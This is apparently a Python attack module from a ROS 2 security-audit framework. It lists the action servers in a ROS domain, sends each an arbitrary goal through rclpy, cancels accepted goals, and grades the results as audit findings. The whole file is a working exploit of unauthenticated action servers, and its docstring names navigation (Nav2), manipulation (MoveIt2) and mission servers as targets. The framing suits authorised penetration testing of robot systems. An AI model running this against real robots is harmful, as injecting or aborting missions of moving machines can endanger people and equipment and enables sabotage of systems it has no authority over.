"""
ros2_action_hijack: Send a goal to a ROS 2 action server and cancel it while in
progress. Affects navigation (Nav2), manipulation (MoveIt2), and mission servers.

By default, attacks ALL actions in the domain (historical behavior);
with `action_name`, scope is limited to one action.
"""
from __future__ import annotations

import json
import os
import re
import subprocess

from rosario_contracts import AttackModule, AuditReportSchema, Finding, Severity, TargetParams

_ROS_NAME_RE = re.compile(r"^[A-Za-z0-9_/~-]+$")


def _run_bash(cmd: str, env: dict, timeout: int = 15) -> tuple[str, str, int]:
    result = subprocess.run(
        ["bash", "-c", f"source /opt/ros/humble/setup.bash && {cmd}"],
        capture_output=True, text=True, timeout=timeout, env=env,
    )
    return result.stdout.strip(), result.stderr.strip(), result.returncode


def _send_and_cancel_goal(action_name: str, action_type_str: str, domain_id: int) -> dict:
    """Send an empty goal (default type fields) to `action_name` and, if
    accepted, immediately cancel it through the real rclpy actions API
    (ActionClient.cancel_goal_async) — not a CLI/signal trick: this is what
    demonstrates both goal injection and real control over the mission
    lifecycle (previously, the module claimed "cancels goals in progress" in its
    docstring/MITRE without the code ever actually canceling anything).

    Returns a dict with accepted/cancelled/cancel_error/send_error — all
    best-effort; any failure is reported in the *_error field instead of
    launching (the caller chooses severity based on what was achieved)."""
    import rclpy
    from rclpy.action import ActionClient
    from rosidl_runtime_py.utilities import get_action

    result = {"accepted": False, "cancelled": False, "send_error": None, "cancel_error": None}

    try:
        action_cls = get_action(action_type_str)
    except Exception as e:
        result["send_error"] = f"unresolvable type '{action_type_str}': {e}"
        return result

    os.environ["ROS_DOMAIN_ID"] = str(domain_id)
    rclpy.init(args=None)
    node = None
    client = None
    try:
        node = rclpy.create_node("rosario_action_hijacker")
        client = ActionClient(node, action_cls, action_name)
        if not client.wait_for_server(timeout_sec=5.0):
            result["send_error"] = "server did not respond to wait_for_server (5s)"
            return result

        goal_msg = action_cls.Goal()  # default fields — the schema need not be known
        send_future = client.send_goal_async(goal_msg)
        rclpy.spin_until_future_complete(node, send_future, timeout_sec=5.0)
        goal_handle = send_future.result()
        if goal_handle is None:
            result["send_error"] = "no response from server to goal (timeout)"
            return result
        if not goal_handle.accepted:
            result["send_error"] = "goal rejected by server"
            return result
        result["accepted"] = True

        cancel_future = goal_handle.cancel_goal_async()
        rclpy.spin_until_future_complete(node, cancel_future, timeout_sec=5.0)
        cancel_response = cancel_future.result()
        if cancel_response is None:
            result["cancel_error"] = "no response from server to cancellation (timeout)"
        elif getattr(cancel_response, "return_code", None) == 0:
            result["cancelled"] = True
        else:
            # return_code != 0 is usually ERROR_GOAL_TERMINATED (3): the goal already
            # had completed before the cancellation arrived — this is not a
            # module failure; some goals complete too quickly to be
            # canceled in practice; report this accurately, do not
            # inflate this to "cancelled" anyway.
            result["cancel_error"] = f"cancellation rejected/late (return_code={getattr(cancel_response, 'return_code', '?')})"
    except Exception as e:
        result["send_error"] = result["send_error"] or f"{type(e).__name__}: {e}"
    finally:
        try:
            if client is not None:
                client.destroy()
        except Exception:
            pass
        try:
            if node is not None:
                node.destroy_node()
        except Exception:
            pass
        try:
            rclpy.shutdown()
        except Exception:
            pass
    return result


class ROS2ActionHijackModule(AttackModule):
    MODULE_NAME = "ros2_action_hijack"
    ROS_VERSION = "2"
    PHASE = "exploit"
    DEFAULT_DURATION = 15
    DESCRIPTION = "Send a goal and cancel it while active on ROS 2 action servers (one specific server, or all if unspecified)."
    REQUIRED_PARAMS = []
    OPTIONAL_PARAMS = ["action_name", "duration_seconds"]

    def validate_params(self, params: TargetParams) -> None:
        pass

    def run(self, params: TargetParams) -> AuditReportSchema:
        env = {**os.environ, "ROS_DOMAIN_ID": str(int(params.ros_domain_id))}

        findings: list[Finding] = []
        evidence: dict = {
            "domain_id": params.ros_domain_id,
            "action_name_filter": params.action_name,
            "actions_found": [],
            "goals_sent": [],
        }

        self.log.info(f"Enumerating action servers (domain_id={params.ros_domain_id})...")

        raw_out, _, _ = _run_bash("ros2 action list -t", env)
        lines = [l.strip() for l in raw_out.splitlines() if l.strip() and not l.startswith("WARNING")]

        actions = []
        for line in lines:
            if " [" in line and line.endswith("]"):
                name, type_part = line.rsplit(" [", 1)
                atype = type_part.rstrip("]")
            else:
                name = line
                atype = "unknown"
            actions.append({"name": name.strip(), "type": atype})

        # Limit the attack to a specific action if requested (previously it always attacked
        # ALL — no individual scope, even when launched from the node
        # of a specific action in the graph).
        if params.action_name:
            actions = [a for a in actions if a["name"] == params.action_name]
            if not actions:
                findings.append(
                    Finding(
                        title=f"Action '{params.action_name}' not found",
                        description="There is currently no action server with that name in the domain "
                                    "(it may have disappeared since reconnaissance, or the name may be incorrect).",
                        evidence=f"domain_id={params.ros_domain_id}, action_name={params.action_name}",
                        severity=Severity.INFO,
                    )
                )
                return AuditReportSchema(
                    session_id=params.audit_session_id,
                    module_name=self.MODULE_NAME,
                    severity=Severity.INFO,
                    summary=f"Action '{params.action_name}' not found.",
                    findings=findings,
                    raw_output=json.dumps(evidence, indent=2),
                    success=True,
                )

        evidence["actions_found"] = actions
        self.log.info(f"Action servers in scope: {len(actions)}")

        if not actions:
            findings.append(
                Finding(
                    title="No active action servers found",
                    description="There are no action servers in the domain or they are inaccessible.",
                    evidence=f"domain_id={params.ros_domain_id}",
                    severity=Severity.INFO,
                )
            )
            return AuditReportSchema(
                session_id=params.audit_session_id,
                module_name=self.MODULE_NAME,
                severity=Severity.INFO,
                summary="No action servers found.",
                findings=findings,
                raw_output=json.dumps(evidence, indent=2),
                success=True,
            )

        # Exposure finding
        findings.append(
            Finding(
                title=f"{len(actions)} action server(s) accessible without authentication",
                description="Action servers are accessible to any ROS 2 client in the domain.",
                evidence=", ".join(a["name"] for a in actions),
                severity=Severity.HIGH,
            )
        )

        # Cap at 5 when attacking the entire domain (prevents an unbounded run);
        # no cap when a specific action_name is provided (always one).
        targets = actions if params.action_name else actions[:5]
        for action in targets:
            aname = action["name"]
            if not _ROS_NAME_RE.match(aname) or action["type"] == "unknown":
                continue

            self.log.info(f"Sending goal to {aname} ({action['type']})...")
            outcome = _send_and_cancel_goal(aname, action["type"], params.ros_domain_id)
            evidence["goals_sent"].append({"action": aname, "type": action["type"], **outcome})

            if outcome["accepted"] and outcome["cancelled"]:
                self.log.warning(f"[HIJACK] Goal ACCEPTED and CANCELLED on {aname}")
                findings.append(
                    Finding(
                        title=f"Goal sent and cancelled on {aname} (control confirmed)",
                        description=f"Action server '{aname}' accepted an arbitrary goal and its cancellation "
                                    f"without authentication — an attacker can inject and abort missions at will.",
                        evidence=f"type: {action['type']}",
                        severity=Severity.CRITICAL,
                        confidence="confirmed",
                    )
                )
            elif outcome["accepted"]:
                self.log.warning(f"[HIJACK] Goal ACCEPTED on {aname} (cancellation: {outcome['cancel_error']})")
                findings.append(
                    Finding(
                        title=f"Arbitrary goal ACCEPTED by {aname}",
                        description=f"Action server '{aname}' accepted a goal without validation (effect confirmed). "
                                    f"Cancellation was not confirmed: {outcome['cancel_error']}.",
                        evidence=f"type: {action['type']}",
                        severity=Severity.CRITICAL,
                        confidence="confirmed",
                    )
                )
            else:
                self.log.info(f"[HIJACK] {aname}: {outcome['send_error']}")
                findings.append(
                    Finding(
                        title=f"Goal sent to {aname} without confirmed acceptance",
                        description=f"A goal was sent to '{aname}', but acceptance was not confirmed: "
                                    f"{outcome['send_error']}. The endpoint is reachable, but no effect was confirmed.",
                        evidence=f"type: {action['type']}",
                        severity=Severity.MEDIUM,
                        confidence="potential",
                    )
                )

        severity = Severity.CRITICAL if any(f.severity == Severity.CRITICAL for f in findings) else Severity.HIGH

        confirmed = sum(1 for g in evidence["goals_sent"] if g.get("accepted"))
        cancelled = sum(1 for g in evidence["goals_sent"] if g.get("cancelled"))
        self.log.success(f"Action hijack complete: {len(actions)} in scope, {confirmed} goals accepted, {cancelled} cancelled")

        return AuditReportSchema(
            session_id=params.audit_session_id,
            module_name=self.MODULE_NAME,
            severity=severity,
            summary=f"{len(actions)} action server(s) in scope. {confirmed} goal(s) accepted, {cancelled} cancelled.",
            findings=findings,
            raw_output=json.dumps(evidence, indent=2),
            success=True,
        )
